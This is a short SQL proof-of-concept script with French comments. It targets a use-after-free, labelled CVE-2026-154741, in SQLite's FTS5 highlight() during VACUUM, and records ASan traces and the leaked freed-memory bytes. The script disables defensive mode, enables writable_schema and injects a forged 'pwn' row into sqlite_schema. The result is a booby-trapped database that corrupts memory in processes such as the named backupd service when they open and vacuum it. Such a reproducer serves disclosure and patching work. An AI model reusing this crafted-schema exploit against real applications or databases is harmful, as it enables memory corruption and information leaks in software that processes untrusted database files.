-- CVE-2026-154741 (UAF highlight() dans un lookup external-content) via VACUUM.
-- Base : target/content externe = vue v qui appelle highlight() ; la table FTS5
-- a (content=v) est interrogee par la ligne falsifiee pwn.
-- Sous ASan : heap-use-after-free READ of size 4101 dans strlen -> fts5HighlightAppend
--            (pile : fts5ColumnMethod <- fts5SeekCursor <- ... <- execSql <- sqlite3RunVacuum).
-- Sans ASan (glibc) : VACUUM rc=0 ; le corps commence par les octets de la
--            delimiteure liberee (zeros dans nos essais ; pas de pointeur observe).
-- Note : trusted_schema est ON par defaut pour sqlite3_open_v2 (comme backupd) ;
--        le CLI le met a 0, d'ou PRAGMA trusted_schema=ON dans le PoC forum.
.dbconfig defensive off
CREATE VIRTUAL TABLE b USING fts5(x);
INSERT INTO b VALUES(1);
CREATE VIEW v AS
  SELECT 1 AS id,
         CASE WHEN b=2 THEN highlight(b.x,0,printf('%04100d',x),']')
              ELSE 'alpha' END AS body
  FROM b;
CREATE VIRTUAL TABLE a USING fts5(body,content=v,content_rowid=id);
INSERT INTO a(rowid,body) VALUES(1,'alpha');
CREATE VIEW pwn AS SELECT 1 AS z;
PRAGMA writable_schema=ON;
INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql) VALUES('table','pwn','pwn',2,'CREATE TABLE IF NOT EXISTS pwn AS SELECT hex(substr(CAST(body AS BLOB),1,48)) AS v FROM a(''alpha'')');
